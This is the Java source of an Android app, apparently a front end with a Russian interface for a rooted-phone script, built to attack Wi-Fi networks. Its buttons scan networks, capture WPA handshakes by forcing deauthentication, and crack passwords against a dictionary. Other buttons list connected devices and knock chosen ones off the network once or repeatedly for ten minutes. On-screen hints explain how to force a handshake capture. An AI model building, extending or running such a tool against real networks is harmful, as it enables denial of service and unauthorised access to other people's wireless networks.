package org.roofvsfox.s10ctl;

import android.app.Activity;
import android.os.Bundle;
import android.widget.*;
import android.view.View;
import android.view.Gravity;
import android.graphics.Color;
import android.content.SharedPreferences;
import java.io.*;
import java.util.ArrayList;
import java.util.List;

public class MainActivity extends Activity {
    private ScrollView cxScroll;
    private TextView badge;
    private TextView progress;
    private TextView clientsInfo;
    private TextView log;
    private Spinner spinner;
    private Spinner clientSpinner;
    private LinearLayout checks;
    private EditText noteInput;
    private final List<String[]> nets = new ArrayList<>();
    private final List<String> clients = new ArrayList<>();
    private final List<CheckBox> clientChecks = new ArrayList<>();
    private SharedPreferences prefs;
    private volatile boolean busy = false;
    private final android.os.Handler ticker = new android.os.Handler(android.os.Looper.getMainLooper());
    private static final String SCRIPT = "/data/local/tmp/s10ctl.sh";

    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);
        prefs = getSharedPreferences("s10ctl", MODE_PRIVATE);
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        int pad = (int)(8 * getResources().getDisplayMetrics().density);
        root.setPadding(pad, pad, pad, pad);

        badge = new TextView(this);
        badge.setText("Рукопожатие не поймано");
        badge.setTextColor(Color.WHITE);
        badge.setTextSize(14);
        badge.setGravity(Gravity.CENTER);
        badge.setPadding(pad, pad, pad, pad);
        badge.setBackgroundColor(0xFF616161);
        root.addView(badge);

        progress = new TextView(this);
        progress.setTextSize(18);
        progress.setTypeface(android.graphics.Typeface.DEFAULT_BOLD);
        progress.setTextColor(Color.WHITE);
        progress.setGravity(Gravity.CENTER);
        progress.setPadding(pad, pad, pad, pad);
        progress.setBackgroundColor(0xFFFF6D00);
        progress.setVisibility(android.view.View.GONE);
        root.addView(progress);

        ScrollView controlsScroll = new ScrollView(this);
        LinearLayout controls = new LinearLayout(this);
        controls.setOrientation(LinearLayout.VERTICAL);
        controlsScroll.addView(controls);

        TextView hints = new TextView(this);
        hints.setText("1 скан · 2 поймать рукопожатие (45 с, сам выбивает клиентов деаутами) · 3 отключить всю сеть · 4 подобрать пароль · 5 найти устройства\n"
            + "6/7 отключить всех/выбранное ОДИН РАЗ — клиент выбьет, он переподключится сам\n"
            + "8/9 держать отключёнными — деауты повторяются, пока не нажмёшь 10 «Стоп»\n"
            + "галочки — для нескольких устройств; отключение клиентов НЕ стирает пойманное рукопожатие —\n"
            + "файл остаётся, кнопка 4 работает по нему в любой момент\n"
            + "чтобы поймать рукопожатие: во время 45-секундного захвата переключи Wi-Fi\n"
            + "на другом устройстве (телефон/ноутбук) — его переподключение попадёт в дамп");
        hints.setTextSize(11);
        hints.setTextColor(Color.DKGRAY);
        controls.addView(hints);

        Button stop = new Button(this);
        stop.setText("10. СТОП — прекратить деауты");
        controls.addView(stop);

        Button scan = new Button(this);
        scan.setText("1. Сканировать сети");
        controls.addView(scan);

        spinner = new Spinner(this);
        controls.addView(spinner);

        LinearLayout row = new LinearLayout(this);
        Button cap = new Button(this);
        cap.setText("2. Поймать рукопожатие");
        Button deauth = new Button(this);
        deauth.setText("3. Отключить всю сеть");
        row.addView(cap); row.addView(deauth);
        controls.addView(row);

        Button crack = new Button(this);
        crack.setText("4. Подобрать пароль");
        controls.addView(crack);

        Button findClients = new Button(this);
        findClients.setText("5. Найти подключённые устройства");
        controls.addView(findClients);

        clientSpinner = new Spinner(this);
        controls.addView(clientSpinner);

        LinearLayout cinfo = new LinearLayout(this);
        cinfo.setOrientation(LinearLayout.HORIZONTAL);
        clientsInfo = new TextView(this);
        clientsInfo.setTextSize(11);
        clientsInfo.setTextColor(Color.DKGRAY);
        clientsInfo.setText("Список пуст — нажми 5, чтобы найти устройства");
        cinfo.addView(clientsInfo, new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        Button clearClients = new Button(this);
        clearClients.setText("Очистить");
        clearClients.setTextSize(11);
        cinfo.addView(clearClients);
        controls.addView(cinfo);

        ScrollView cscroll = new ScrollView(this);
        cscroll.setId(0x1234);
        cxScroll = cscroll;
        checks = new LinearLayout(this);
        checks.setOrientation(LinearLayout.VERTICAL);
        cscroll.addView(checks);
        cscroll.setVisibility(android.view.View.GONE);
        controls.addView(cscroll, new LinearLayout.LayoutParams(
            LinearLayout.LayoutParams.MATCH_PARENT, 620));

        LinearLayout noteRow = new LinearLayout(this);
        noteInput = new EditText(this);
        noteInput.setHint("заметка к устройству");
        noteInput.setTextSize(12);
        Button saveNote = new Button(this);
        saveNote.setText("Сохранить");
        noteRow.addView(noteInput, new LinearLayout.LayoutParams(0,
            LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        noteRow.addView(saveNote);
        controls.addView(noteRow);

        LinearLayout row2 = new LinearLayout(this);
        Button kickAll = new Button(this);
        kickAll.setText("6. Отключить всех (раз)");
        Button kickOne = new Button(this);
        kickOne.setText("7. Отключить выбранное (раз)");
        row2.addView(kickAll); row2.addView(kickOne);
        controls.addView(row2);

        LinearLayout row3 = new LinearLayout(this);
        Button kickChecked = new Button(this);
        kickChecked.setText("Отключить отмеченные (раз)");
        Button holdChecked = new Button(this);
        holdChecked.setText("Держать отмеченные (цикл)");
        row3.addView(kickChecked); row3.addView(holdChecked);
        controls.addView(row3);

        LinearLayout row4 = new LinearLayout(this);
        Button holdAll = new Button(this);
        holdAll.setText("8. Держать всех (цикл)");
        Button holdOne = new Button(this);
        holdOne.setText("9. Держать выбранное (цикл)");
        row4.addView(holdAll); row4.addView(holdOne);
        controls.addView(row4);

        root.addView(controlsScroll, new LinearLayout.LayoutParams(
            LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f));

        log = new TextView(this);
        log.setTextColor(Color.WHITE);
        log.setTextSize(10);
        log.setBackgroundColor(Color.BLACK);
        ScrollView sc = new ScrollView(this);
        sc.setBackgroundColor(Color.BLACK);
        sc.addView(log);
        root.addView(sc, new LinearLayout.LayoutParams(
            LinearLayout.LayoutParams.MATCH_PARENT, 420));

        for (int i = 0; i < controls.getChildCount(); i++) {
            android.view.View v = controls.getChildAt(i);
            if (v instanceof Button) ((Button) v).setTextSize(12);
        }
        setContentView(root);

        String savedLog = prefs.getString("last_log", "");
        if (!savedLog.isEmpty()) log.setText(savedLog);
        String bt = prefs.getString("badge_text", null);
        if (bt != null) {
            badge.setText(bt);
            badge.setBackgroundColor(prefs.getInt("badge_color", 0xFF616161));
        }

        clearClients.setOnClickListener(v -> {
            clients.clear();
            prefs.edit().remove("clients").remove("clients_time").apply();
            clientsInfo.setText("Список пуст — нажми 5, чтобы найти устройства");
            checks.removeAllViews();
            clientChecks.clear();
            if (cxScroll != null) cxScroll.setVisibility(android.view.View.GONE);
            clientsInfo.setText("Список очищен");
        });
        scan.setOnClickListener(v -> runAsync("scan", 150, this::fillNets));
        cap.setOnClickListener(v -> {
            String[] n = selected();
            if (n == null) { log.setText("Сначала выбери сеть"); return; }
            runAsync("capturekick2 " + n[0] + " " + n[2] + " 45 /data/local/tmp/capauto.pcap " + checkedMacs(), 220, this::badgeHandshake);
        });
        deauth.setOnClickListener(v -> {
            String[] n = selected();
            if (n == null) { log.setText("Сначала выбери сеть"); return; }
            runAsync("deauth " + n[0] + " 20", 150, null);
        });
        crack.setOnClickListener(v -> {
            String[] n = selected();
            if (n == null) { log.setText("Сначала выбери сеть"); return; }
            runAsync("crack /data/local/tmp/capauto.pcap " + n[0], 900, this::badgeCrack);
        });
        findClients.setOnClickListener(v -> {
            String[] n = selected();
            if (n == null) { log.setText("Сначала выбери сеть"); return; }
            runAsync("clients " + n[0] + " " + n[2] + " 20", 120, this::fillClients);
        });
        saveNote.setOnClickListener(v -> {
            int pos = clientSpinner.getSelectedItemPosition();
            if (pos < 0 || pos >= clients.size()) { log.setText("Выбери устройство"); return; }
            String mac = clients.get(pos);
            prefs.edit().putString("note_" + mac, noteInput.getText().toString()).apply();
            fillClients(""); // обновить подписи
            log.setText("Заметка сохранена для " + mac);
        });
        kickAll.setOnClickListener(v -> {
            String[] n = selected();
            if (n == null) { log.setText("Сначала выбери сеть"); return; }
            runAsync("kickall " + n[0] + " " + join(clients) + " 5", 150, null);
        });
        kickOne.setOnClickListener(v -> {
            String mac = selectedClient();
            if (mac == null) { log.setText("Сначала найди устройства"); return; }
            runAsync("kick " + selected()[0] + " " + mac + " 10", 150, null);
        });
        kickChecked.setOnClickListener(v -> {
            String list = checkedMacs();
            if (list.isEmpty()) { log.setText("Отметь устройства галочками"); return; }
            runAsync("kickmulti " + selected()[0] + " " + list + " 5", 150, null);
        });
        holdChecked.setOnClickListener(v -> {
            String list = checkedMacs();
            if (list.isEmpty()) { log.setText("Отметь устройства галочками"); return; }
            runAsync("hold list " + selected()[0] + " " + list + " 600", 660, null);
        });
        holdAll.setOnClickListener(v -> {
            String[] n = selected();
            if (n == null) { log.setText("Сначала выбери сеть"); return; }
            runAsync("hold all " + n[0] + " " + join(clients) + " 600", 660, null);
        });
        holdOne.setOnClickListener(v -> {
            String mac = selectedClient();
            if (mac == null) { log.setText("Сначала найди устройства"); return; }
            runAsync("hold one " + selected()[0] + " " + mac + " 600", 660, null);
        });
        stop.setOnClickListener(v -> {
            try {
                File f = new File(appDir(), "stop");
                FileWriter w = new FileWriter(f);
                w.write("1"); w.close();
                log.setText("Стоп-сигнал отправлен");
            } catch (Exception ex) { log.setText("EXC: " + ex); }
        });
    }

    private void badgeHandshake(String out) {
        java.util.regex.Matcher m = java.util.regex.Pattern
            .compile("EAPOL=(\\d+)").matcher(out == null ? "" : out);
        int n = m.find() ? Integer.parseInt(m.group(1)) : 0;
        if (n >= 2) {
            String t = new java.text.SimpleDateFormat("HH:mm", java.util.Locale.getDefault())
                .format(new java.util.Date());
            prefs.edit().putString("hs_time", t).putInt("hs_eapol", n).apply();
            setBadge("Рукопожатие поймано (EAPOL=" + n + ", " + t + ") — можно подбирать", 0xFF2E7D32);
        }
        else if (out != null && out.contains("EAPOL=0")) setBadge("Рукопожатия нет — нужен клиент, который переподключится", 0xFFC62828);
        else setBadge("Рукопожатие не поймано", 0xFF616161);
    }

    private void badgeCrack(String out) {
        if (out != null && out.contains("KEY FOUND"))
            setBadge("Пароль найден — смотри лог ниже", 0xFF2E7D32);
        else if (out != null && (out.contains("Passphrase not in") || out.contains("No valid")))
            setBadge("Рукопожатие есть, но пароля нет в словаре", 0xFFF9A825);
    }

    private void setBadge(String text, int color) {
        badge.setText(text);
        badge.setBackgroundColor(color);
        prefs.edit().putString("badge_text", text).putInt("badge_color", color).apply();
    }

    private void persist() {
        String t = log.getText().toString();
        if (t.length() > 12000) t = t.substring(t.length() - 12000);
        prefs.edit().putString("last_log", t).apply();
    }

    private String[] selected() {
        if (nets.isEmpty() || spinner.getSelectedItemPosition() < 0) return null;
        return nets.get(spinner.getSelectedItemPosition());
    }
    private String selectedClient() {
        if (clients.isEmpty() || clientSpinner.getSelectedItemPosition() < 0) return null;
        return clients.get(clientSpinner.getSelectedItemPosition());
    }
    private String checkedMacs() {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < clientChecks.size(); i++) {
            Object tag = clientChecks.get(i).getTag();
            if (clientChecks.get(i).isChecked() && tag != null) {
                if (sb.length() > 0) sb.append(',');
                sb.append(tag.toString());
            }
        }
        return sb.toString();
    }
    private String join(List<String> l) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < l.size(); i++) { if (i > 0) sb.append(','); sb.append(l.get(i)); }
        if (sb.length() == 0) sb.append("none");
        return sb.toString();
    }

    private void fillNets(String out) {
        nets.clear();
        List<String> labels = new ArrayList<>();
        for (String line : out.split("\n")) {
            String[] p = line.trim().split("\\|");
            if (p.length < 3) continue;
            String ch = p[2].replace("ch=", "");
            nets.add(new String[]{p[0], p[1], ch});
            labels.add(p[1] + "  (" + p[0] + ", ch " + ch + ")");
        }
        ArrayAdapter<String> ad = new ArrayAdapter<>(this,
            android.R.layout.simple_spinner_item, labels);
        ad.setDropDownViewResource(android.R.layout.simple_spinner_dropdown_item);
        spinner.setAdapter(ad);
        if (nets.isEmpty()) { log.setText("Сети не найдены\n" + out); persist(); }
    }

    private void fillClients(String out) {
        List<String> parsed = new ArrayList<>();
        for (String line : out.split("\n")) {
            String t = line.trim();
            if (t.matches("[0-9a-fA-F]{2}(:[0-9a-fA-F]{2}){5}")) parsed.add(t);
        }
        if (!parsed.isEmpty()) clients.clear();
        if (parsed.isEmpty() && clients.isEmpty()) { log.setText("Устройства не найдены\n" + out); persist(); return; }
        if (!parsed.isEmpty()) clients.addAll(parsed);
        List<String> labels = new ArrayList<>();
        for (String mac : clients) {
            String note = prefs.getString("note_" + mac, "");
            labels.add(note.isEmpty() ? mac : mac + " — " + note);
        }
        ArrayAdapter<String> ad = new ArrayAdapter<>(this,
            android.R.layout.simple_spinner_item, labels);
        ad.setDropDownViewResource(android.R.layout.simple_spinner_dropdown_item);
        clientSpinner.setAdapter(ad);
        String tm = new java.text.SimpleDateFormat("HH:mm", java.util.Locale.getDefault())
            .format(new java.util.Date());
        prefs.edit().putString("clients", join(clients)).putString("clients_time", tm).apply();
        if (clientsInfo != null) clientsInfo.setText("Найдено устройств: " + clients.size() + " (в " + tm + ")");
        buildClientRows();
    }

    private void buildClientRows() {
        checks.removeAllViews();
        clientChecks.clear();
        if (cxScroll != null) cxScroll.setVisibility(clients.isEmpty() ? android.view.View.GONE : android.view.View.VISIBLE);
        for (final String mac : clients) {
            LinearLayout rowc = new LinearLayout(this);
            rowc.setOrientation(LinearLayout.HORIZONTAL);
            final CheckBox cb = new CheckBox(this);
            String note = prefs.getString("note_" + mac, "");
            cb.setText(note.isEmpty() ? mac : mac + " — " + note);
            cb.setTextSize(11);
            cb.setTag(mac);
            rowc.addView(cb, new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1.2f));
            final EditText et = new EditText(this);
            et.setHint("заметка");
            et.setTextSize(11);
            et.setSingleLine(true);
            et.setText(note);
            et.addTextChangedListener(new android.text.TextWatcher() {
                public void beforeTextChanged(CharSequence s1, int a, int b, int c) {}
                public void onTextChanged(CharSequence s1, int a, int b, int c) {}
                public void afterTextChanged(android.text.Editable e) {
                    String v = e.toString().trim();
                    prefs.edit().putString("note_" + mac, v).apply();
                    cb.setText(v.isEmpty() ? mac : mac + " — " + v);
                }
            });
            rowc.addView(et, new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
            checks.addView(rowc);
            clientChecks.add(cb);
        }
    }

    private File appDir() {
        File d = getExternalFilesDir(null);
        if (d == null) d = new File("/sdcard/Android/data/org.roofvsfox.s10ctl/files");
        d.mkdirs();
        return d;
    }

    private void runAsync(String cmd, java.util.function.Consumer<String> done) {
        runAsync(cmd, 180, done);
    }
    private void runAsync(String cmd, int timeout, java.util.function.Consumer<String> done) {
        if (busy) {
            log.append("\n[занято] уже выполняется другая команда — дождись её окончания");
            return;
        }
        busy = true;
        final long t0 = System.currentTimeMillis();
        final String name = cmd.length() > 42 ? cmd.substring(0, 42) + "…" : cmd;
        progress.setVisibility(android.view.View.VISIBLE);
        final Runnable[] tick = new Runnable[1];
        tick[0] = () -> {
            long el = (System.currentTimeMillis() - t0) / 1000;
            progress.setText("⏳ ВЫПОЛНЯЕТСЯ  " + el + " с\n" + name);
            if (busy) ticker.postDelayed(tick[0], 1000);
        };
        ticker.post(tick[0]);
        log.setText("=== " + cmd + " ===\nожидание ответа…");
        new Thread(() -> {
            String out = exec(cmd, timeout);
            long el = (System.currentTimeMillis() - t0) / 1000;
            runOnUiThread(() -> {
                busy = false;
                progress.setVisibility(android.view.View.GONE);
                if (done != null) done.accept(out);
                log.append("\n" + out + "\n=== готово за " + el + " с ===");
                persist();
            });
        }).start();
    }

    private String exec(String cmd, int timeoutSec) {
        File dir = appDir();
        File out = new File(dir, "out");
        File req = new File(dir, "cmd");
        out.delete();
        try {
            FileWriter w = new FileWriter(req);
            w.write(cmd);
            w.close();
        } catch (Exception ex) { return "EXC: " + ex; }
        long deadline = System.currentTimeMillis() + timeoutSec * 1000L;
        while (System.currentTimeMillis() < deadline) {
            if (out.exists()) {
                try {
                    StringBuilder sb = new StringBuilder();
                    BufferedReader r = new BufferedReader(new FileReader(out));
                    String l;
                    while ((l = r.readLine()) != null) sb.append(l).append('\n');
                    r.close();
                    out.delete();
                    return sb.toString();
                } catch (Exception ex) { return "EXC: " + ex; }
            }
            try { Thread.sleep(500); } catch (InterruptedException ie) {}
        }
        return "TIMEOUT: команда не завершилась";
    }
}
